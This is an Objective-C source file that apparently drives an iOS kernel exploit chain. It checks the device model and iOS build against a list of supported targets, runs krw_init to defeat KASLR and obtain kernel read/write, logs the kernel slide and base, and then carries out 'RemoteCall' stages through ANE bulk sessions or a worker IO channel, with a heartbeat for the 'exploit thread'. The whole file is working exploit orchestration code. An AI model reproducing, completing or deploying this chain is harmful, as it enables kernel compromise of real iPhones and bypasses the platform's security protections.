#import "bridging_header.h"
#import "bulk_session_lease.h"
#import "demo_target.h"
#import "remotecall/duo_milestone.h"
#import "remotecall/duo_worker_io.h"
#import "krw.h"
#import "rc_compat.h"
#import "remotecall.h"

static void DemoLog(NSString *line)
{
    NSLog(@"[Demo] %@", line);
    static NSFileHandle *handle;
    static dispatch_once_t once;
    static NSObject *lock;
    dispatch_once(&once, ^{
        lock = [NSObject new];
        NSString *path = [NSHomeDirectory()
            stringByAppendingPathComponent:@"Documents/Demo.log"];
        if (![NSFileManager.defaultManager fileExistsAtPath:path]) {
            [NSFileManager.defaultManager createFileAtPath:path
                                                  contents:nil
                                                attributes:nil];
        }
        handle = [NSFileHandle fileHandleForWritingAtPath:path];
        [handle seekToEndOfFile];
    });

    NSData *data = [[line stringByAppendingString:@"\n"]
        dataUsingEncoding:NSUTF8StringEncoding];
    @synchronized (lock) {
        @try {
            [handle writeData:data];
        } @catch (__unused NSException *exception) {
        }
    }
}

// Public mirror for the RemoteCall code and other translation units.
void RCDemoLog(NSString *line) { DemoLog(line); }

// Liveness heartbeat: if the exploit thread wedges in a blocking driver call
// we need to distinguish "still running" from "process was killed".
static volatile int g_demoBusy = 0;
static dispatch_source_t g_demoHeartbeat;

static void StartDemoHeartbeat(void)
{
    static dispatch_once_t onceToken;
    dispatch_once(&onceToken, ^{
        g_demoHeartbeat = dispatch_source_create(DISPATCH_SOURCE_TYPE_TIMER,
            0, 0, dispatch_get_global_queue(QOS_CLASS_UTILITY, 0));
        dispatch_source_set_timer(g_demoHeartbeat,
            dispatch_time(DISPATCH_TIME_NOW, 5 * NSEC_PER_SEC),
            5 * NSEC_PER_SEC, NSEC_PER_SEC);
        dispatch_source_set_event_handler(g_demoHeartbeat, ^{
            if (g_demoBusy) {
                RCDemoLog([NSString stringWithFormat:
                    @"HEARTBEAT busy=%d phase=%s", g_demoBusy,
                    g_demoBusy == 2 ? "rc" : "krw_init"]);
            }
        });
        dispatch_resume(g_demoHeartbeat);
    });
}

static void ReportRemoteCallStage(void (^report)(DemoPhase), NSInteger stage)
{
    switch (stage) {
        case 0: report(DemoPhaseFind); break;
        case 1: report(DemoPhaseRemoteCall); break;
        case 2: report(DemoPhaseRemoteCall2); break;
        case 3: report(DemoPhaseRemoteCall3); break;
        default: break;
    }
}

static BOOL RunDuo(void (^report)(DemoPhase))
{
    RCDuoWorkerIOPrepareLocalToken();
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        RCDuoWorkerIOServer();
    });

    RCDuoWorkerIO io = {.fd = -1};
    NSError *error = nil;
    BOOL connected = RCDuoWorkerIOConnect(&io, NULL, &error);
    BOOL attached = connected && krw_duo_attach_worker_io(&io, &error);
    BOOL passed = attached && krw_duo_remote_call(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    }, ^(NSString *line) {
        DemoLog(line);
    }, &error);

    if (attached) krw_duo_detach_worker_io();
    if (io.fd >= 0 && !krw_duo_worker_io_quarantined()) {
        RCDuoWorkerIOQuiesce(&io, NULL);
        RCDuoWorkerIOClose(&io);
    }
    if (!passed) {
        DemoLog([NSString stringWithFormat:@"Duo RemoteCall failed: %@",
            error.localizedDescription ?: @"unknown error"]);
    }
    return passed;
}

static BOOL RunLegacy(KRWInfo info, void (^report)(DemoPhase))
{
    rc_compat_init(info.kernelSlide);

    // Stable-socket targets (24B156 sockets, and iPhone13,1 at 24A446) have
    // already stopped ANE inside krw_init: kread/kwrite go through the socket,
    // so there is no ANE bulk session to open or close.
    BOOL stableSocket = info.primitiveReadSize == sizeof(uint64_t) &&
        info.sourceGuardSize == 0;

    NSString *error = nil;
    if (!stableSocket && !RCBulkSessionBegin(&error)) {
        DemoLog([NSString stringWithFormat:
            @"bulk session begin failed; reboot before retrying: %@", error]);
        return NO;
    }

    int status = rc_run(^(NSInteger stage) {
        ReportRemoteCallStage(report, stage);
    });

    if (!stableSocket) {
        NSString *endError = nil;
        if (!RCBulkSessionEnd(&endError)) {
            DemoLog([NSString stringWithFormat:
                @"bulk session end failed; reboot before retrying: %@", endError]);
            return NO;
        }
    }
    if (status != 0) {
        DemoLog([NSString stringWithFormat:@"RemoteCall failed: %d", status]);
        return NO;
    }
    return YES;
}

void RemoteCallRun(void (^phase)(DemoPhase))
{
    void (^report)(DemoPhase) = [phase copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        g_demoBusy = 1;
        StartDemoHeartbeat();
        NSString *machine = nil;
        NSString *build = nil;
        RCDemoTarget target = RCDemoCurrentTarget(&machine, &build);
        if (target == RCDemoTargetUnsupported) {
            DemoLog([NSString stringWithFormat:@"unsupported target %@/%@",
                machine, build]);
            report(DemoPhaseFailed);
            return;
        }

        if (target == RCDemoTargetLegacy24B156 ||
            target == RCDemoTargetLegacy24A437) {
            NSString *error = nil;
            if (!RCBulkSessionAdmit(&error)) {
                DemoLog(error);
                report(DemoPhaseFailed);
                return;
            }
        }

        report(DemoPhaseKASLR);
        int status = krw_init(^(NSString *line) {
            DemoLog(line);
            if ([line containsString:@"KASLR RESOLVED"] ||
                [line containsString:@"KASLR CACHE HIT"]) {
                report(DemoPhaseExploit);
            }
        });
        if (status != KRWStatusOK) {
            DemoLog([NSString stringWithFormat:@"krw_init failed: %@",
                krw_last_error()]);
            report(DemoPhaseFailed);
            return;
        }

        KRWInfo info = krw_info();
        DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx",
            info.kernelSlide, info.kernelBase]);

        BOOL x1RemoteCall = target == RCDemoTargetDuo24A94425 ||
            target == RCDemoTargetX1Phone24A446;
        g_demoBusy = 2;
        BOOL passed = x1RemoteCall ? RunDuo(report) :
            RunLegacy(info, report);
        g_demoBusy = 0;
        report(passed ? DemoPhaseDone : DemoPhaseFailed);
    });
}
